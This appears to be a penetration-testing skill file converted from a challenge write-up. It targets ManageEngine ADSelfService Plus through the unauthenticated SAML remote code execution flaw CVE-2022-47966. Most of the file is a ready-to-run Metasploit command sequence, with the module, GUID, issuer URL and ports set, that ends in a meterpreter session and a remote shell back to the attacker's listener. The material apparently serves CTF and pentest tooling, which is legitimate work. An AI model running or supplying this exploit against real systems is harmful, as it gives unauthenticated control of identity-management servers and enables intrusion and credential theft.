---
id: challenge-manageengine-adselfservice-plus-61fed7
name: manageEngine adselfservice plus
description: Reference: https://www.rapid7.com/db/modules/exploit/multi/http/manageengine_adselfservice_plus_saml_rce_cve_2022_47966/
category: pwn
triggers: [manageengine adselfservice plus, general, unknown, manageengine, adselfservice, plus]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-f5539761d203
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# manageEngine adselfservice plus

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f5539761d203.json` (`TECH-92A74C982786BB51`)
**Source validation:** `imported`

## When to use

- manageEngine adselfservice plus
- general
- Unknown

## Steps

### 1. Unauthenticated SAML RCE (CVE-2022-47966)

Reference: https://www.rapid7.com/db/modules/exploit/multi/http/manageengine_adselfservice_plus_saml_rce_cve_2022_47966/

```bash
msfconsole
msf> use exploit/multi/http/manageengine_adselfservice_plus_saml_rce_cve_2022_47966
msf> set GUID 43ae36f51da65753530a64b37a510a53
msf> set ISSUER_URL http://example.com/adfs/services/trust
msf> set RHOSTS 
msf> set RPORT 9251
msf> set LHOST 
msf> set LPORT 4444
msf> run
meterpreter> shell
```

## Placeholders to review

`GUID`, `ISSUER_URL`, `RHOSTS`, `RPORT`, `LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
